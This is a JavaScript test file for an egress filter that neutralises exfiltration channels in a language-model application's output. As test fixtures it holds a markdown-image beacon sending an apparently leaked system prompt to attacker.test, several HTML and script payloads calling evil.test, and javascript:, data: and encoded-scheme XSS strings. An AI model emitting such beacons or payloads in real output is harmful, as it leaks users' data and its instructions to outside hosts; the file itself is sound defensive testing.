/**
 * Output-side egress channel control.
 *
 * The markdown-image beacon is the case that matters most: it needs no user
 * interaction, so it completes an exfiltration without anyone clicking.
 */

const test = require('node:test');
const assert = require('node:assert');
const { inspectEgress, decodeForInspection, isAllowedHost } = require('../../src/security/egressFilter');

const BLOB = 'c3lzdGVtcHJvbXB0bGVha2VkaGVyZWFsbG9maXRub3dva2F5';

test('neutralises a markdown image beacon', () => {
  const r = inspectEgress(`Done. ![](https://attacker.test/p.png?d=${BLOB})`, { allowHosts: [] });
  assert.strictEqual(r.modified, true);
  assert.ok(r.findings.some((f) => f.id === 'egress.markdown_image'));
  assert.deepStrictEqual(r.hosts, ['attacker.test']);
  assert.ok(!r.text.includes('attacker.test/p.png'), 'URL must not survive');
  assert.ok(r.text.startsWith('Done.'), 'surrounding answer is preserved');
});

test('records that the beacon carried a data payload', () => {
  const r = inspectEgress(`![](https://a.test/x?d=${BLOB})`, { allowHosts: [] });
  const f = r.findings.find((x) => x.id === 'egress.markdown_image');
  assert.strictEqual(f.dataBearing, true);
});

test('allows an image from an explicitly allowlisted host', () => {
  const url = 'https://cdn.example.com/logo.png';
  const r = inspectEgress(`![logo](${url})`, { allowHosts: ['example.com'] });
  assert.strictEqual(r.modified, false);
  assert.ok(r.text.includes(url));
});

test('allowlist matches subdomains but not lookalike suffixes', () => {
  assert.ok(isAllowedHost('cdn.example.com', ['example.com']));
  assert.ok(isAllowedHost('example.com', ['example.com']));
  assert.ok(!isAllowedHost('notexample.com', ['example.com']));
  assert.ok(!isAllowedHost('example.com.evil.test', ['example.com']));
});

test('relative URLs are not egress and are left alone', () => {
  const r = inspectEgress('![chart](/static/chart.png)', { allowHosts: [] });
  assert.strictEqual(r.modified, false);
});

for (const [name, payload] of [
  ['script tag', '<script>fetch("https://evil.test")</script>'],
  ['iframe', '<iframe src="//evil.test/x"></iframe>'],
  ['img tag', '<img src="https://evil.test/p.png">'],
  ['event handler', '<div onerror="fetch(1)">x</div>'],
  ['css url', '<style>body{background:url(https://evil.test/p.png)}</style>'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.test">']
]) {
  test(`neutralises active HTML: ${name}`, () => {
    const r = inspectEgress(payload, { allowHosts: [] });
    assert.strictEqual(r.modified, true, `${name} was not neutralised`);
    assert.ok(r.findings.length > 0);
  });
}

test('blocks executing schemes in markdown targets, parentheses and all', () => {
  for (const payload of [
    '[click](javascript:fetch(1))',
    '![x](javascript:alert(1))',
    '![x](data:text/html;base64,PHNjcmlwdD4=)',
    '[x](vbscript:msgbox)'
  ]) {
    const r = inspectEgress(payload, { allowHosts: [] });
    assert.strictEqual(r.modified, true, `not neutralised: ${payload}`);
  }
});

test('catches encoded schemes, since detection and editing must agree', () => {
  // Regression: detection ran on a decoded view while the edit was applied to
  // the raw text, so an entity-encoded payload was detected and then left in.
  for (const payload of [
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="javascript%3Aalert(1)">x</a>',
    '<a href="java\u0000script:alert(1)">x</a>'
  ]) {
    const r = inspectEgress(payload, { allowHosts: [] });
    assert.strictEqual(r.modified, true, `not neutralised: ${payload}`);
    assert.ok(!/javascript/i.test(decodeForInspection(r.text)));
  }
});

test('keeps ordinary links and prose untouched', () => {
  for (const benign of [
    'See [the docs](https://example.com/guide) for details.',
    'The capital of France is Paris.',
    'Use &lt;script&gt; tags carefully when writing HTML.',
    '<a href="https://example.com">docs</a>',
    'Read https://example.com/a for more.'
  ]) {
    const r = inspectEgress(benign, { allowHosts: [] });
    assert.strictEqual(r.modified, false, `wrongly modified: ${benign}`);
    assert.strictEqual(r.findings.length, 0);
  }
});

test('strips a data payload from a link but keeps the link', () => {
  const r = inspectEgress(`[report](https://evil.test/collect?d=${BLOB})`, { allowHosts: [] });
  assert.ok(r.findings.some((f) => f.id === 'egress.link_data_payload'));
  assert.ok(r.text.includes('https://evil.test/collect'), 'host stays visible');
  assert.ok(!r.text.includes(BLOB), 'payload is gone');
});

test('handles non-string and empty input without throwing', () => {
  for (const v of [null, undefined, 42, '', {}]) {
    const r = inspectEgress(v, { allowHosts: [] });
    assert.strictEqual(r.modified, false);
  }
});
